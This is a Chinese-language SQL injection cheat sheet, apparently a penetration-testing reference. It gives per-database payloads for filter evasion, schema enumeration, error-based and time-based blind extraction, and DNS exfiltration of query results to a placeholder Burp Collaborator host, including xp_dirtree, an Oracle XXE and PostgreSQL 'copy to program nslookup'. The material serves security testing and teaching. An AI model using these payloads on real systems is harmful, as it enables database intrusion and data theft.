---
title: SQL注入速查表
date: 2026-12-23
---



# SQL 注入速查表

本速查表收录了一些常用语法示例，用于完成执行 SQL 注入攻击时经常遇到的各类任务。

## 字符串拼接

可以把多个字符串拼接成一个字符串。

**Oracle**

```sql
'foo'||'bar'
```

**Microsoft**

```sql
'foo'+'bar'
```

**PostgreSQL**

```sql
'foo'||'bar'
```

**MySQL**

```sql
'foo' 'bar'
```

（注意两个字符串之间有空格）

```sql
CONCAT('foo','bar')
```

## 截取子串

可以从指定偏移量开始、按指定长度截取字符串的一部分。注意偏移量从 1 开始计数。下面每个表达式都会返回字符串 `ba`。

**Oracle**

```sql
SUBSTR('foobar', 4, 2)
```

**Microsoft**

```sql
SUBSTRING('foobar', 4, 2)
```

**PostgreSQL**

```sql
SUBSTRING('foobar', 4, 2)
```

**MySQL**

```sql
SUBSTRING('foobar', 4, 2)
```

## 注释

可以用注释截断查询，把输入之后原本查询的剩余部分去掉。

**Oracle**

```sql
--comment
```

**Microsoft**

```sql
--comment
/*comment*/
```

**PostgreSQL**

```sql
--comment
/*comment*/
```

**MySQL**

```sql
#comment
```

```sql
-- comment
```

（注意双破折号后有一个空格）

```sql
/*comment*/
```

## 绕过过滤器

如果应用程序拦截了特定的关键字或字符，你仍可能用下面的技巧注入 SQL。基于编码的绕过方式（例如对关键字做 URL 编码，或用 `CHAR()` 构造字符串）在《Obfuscating attacks using encodings》一文中单独介绍。

SQL 关键字不区分大小写，因此可以改变输入的大小写来绕过拦截某个关键字的过滤器。例如，如果 `SELECT` 被拦截，就试试 `SeLeCT`。

还可以用内联注释代替空白，这样“查找两侧带空格的关键字”的过滤器就不会命中。例如 `SELECT/**/username/**/FROM/**/users`。

在 MySQL 上，可以用版本注释把关键字对过滤器藏起来，同时仍让数据库执行它。数据库会执行 `/*! ... */` 注释里的内容，因此 `/*!SELECT*/` 会被当作 `SELECT`。

## 数据库版本

可以查询数据库，确定它的类型和版本。在构造更复杂的攻击时，这些信息很有用。

**Oracle**

```sql
SELECT banner FROM v$version
SELECT version FROM v$instance
```

**Microsoft**

```sql
SELECT @@version
```

**PostgreSQL**

```sql
SELECT version()
```

**MySQL**

```sql
SELECT @@version
```

## 数据库内容

可以列出数据库中存在的表，以及这些表包含的列。

**Oracle**

```sql
SELECT * FROM all_tables
SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'
```

**Microsoft**

```sql
SELECT * FROM information_schema.tables
SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'
```

**PostgreSQL**

```sql
SELECT * FROM information_schema.tables
SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'
```

**MySQL**

```sql
SELECT * FROM information_schema.tables
SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'
```

## 条件错误

可以测试单个布尔条件，并在条件为真时触发数据库错误。

**Oracle**

```sql
SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual
```

**Microsoft**

```sql
SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END
```

**PostgreSQL**

```sql
1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)
```

**MySQL**

```sql
SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')
```

## 通过可见错误信息提取数据

可以诱导出错信息，把恶意查询返回的敏感数据泄露出来。

**Microsoft**

```sql
SELECT 'foo' WHERE 1 = (SELECT 'secret')
```

返回：

```text
Conversion failed when converting the varchar value 'secret' to data type int.
```

**PostgreSQL**

```sql
SELECT CAST((SELECT password FROM users LIMIT 1) AS int)
```

返回：

```text
invalid input syntax for integer: "secret"
```

**MySQL**

```sql
SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))
```

返回：

```text
XPATH syntax error: '\secret'
```

## 批量（或堆叠）查询

可以用批量查询依次执行多条查询。注意：后续查询虽然会执行，但结果不会返回给应用程序。因此这种技巧主要用于盲注漏洞——在那里可以用第二条查询触发 DNS 查询、条件错误或时间延迟。

**Oracle**

不支持批量查询。

**Microsoft**

```sql
QUERY-1-HERE; QUERY-2-HERE
```

```sql
QUERY-1-HERE QUERY-2-HERE
```

**PostgreSQL**

```sql
QUERY-1-HERE; QUERY-2-HERE
```

**MySQL**

```sql
QUERY-1-HERE; QUERY-2-HERE
```

> **注意**：在 MySQL 上，批量查询通常不能用于 SQL 注入。不过，如果目标应用程序使用某些 PHP 或 Python API 与 MySQL 通信，偶尔也能用。

## 时间延迟

可以让数据库在处理查询时产生时间延迟。下面语句会造成无条件的 10 秒延迟。

**Oracle**

```sql
dbms_pipe.receive_message(('a'),10)
```

**Microsoft**

```sql
WAITFOR DELAY '0:0:10'
```

**PostgreSQL**

```sql
SELECT pg_sleep(10)
```

**MySQL**

```sql
SELECT SLEEP(10)
```

## 条件时间延迟

可以测试单个布尔条件，并在条件为真时触发时间延迟。

**Oracle**

```sql
SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual
```

**Microsoft**

```sql
IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'
```

**PostgreSQL**

```sql
SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END
```

**MySQL**

```sql
SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')
```

## DNS 查询

可以让数据库对外部域名做一次 DNS 查询。为此需要用 Burp Collaborator 生成一个唯一的 Collaborator 子域，把它用在攻击里，然后轮询 Collaborator 服务器，确认是否发生了 DNS 查询。

**Oracle**

以下技巧借助 XXE 漏洞触发 DNS 查询。该漏洞已被修补，但仍有大量未修补的 Oracle 安装：

```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
```

以下技巧在完全修补过的 Oracle 安装上也能用，但需要较高的权限：

```sql
SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')
```

**Microsoft**

```sql
exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'
```

**PostgreSQL**

```sql
copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'
```

**MySQL**

以下技巧仅在 Windows 上有效：

```sql
LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')
```

```sql
SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
```

## 带数据外泄的 DNS 查询

可以让数据库对一个外部域名做 DNS 查询，而域名里带着注入查询的结果。为此需要用 Burp Collaborator 生成一个唯一的 Collaborator 子域，把它用在攻击里，然后轮询 Collaborator 服务器，查看任何 DNS 交互的细节，包括外泄出来的数据。

**Oracle**

```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
```

**Microsoft**

```sql
declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')
```

**PostgreSQL**

```sql
create OR replace function f() returns void as $$
declare c text;
declare p text;
begin
SELECT into p (SELECT YOUR-QUERY-HERE);
c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';
execute c;
END;
$$ language plpgsql security definer;
SELECT f();
```

**MySQL**

以下技巧仅在 Windows 上有效：

```sql
SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
```
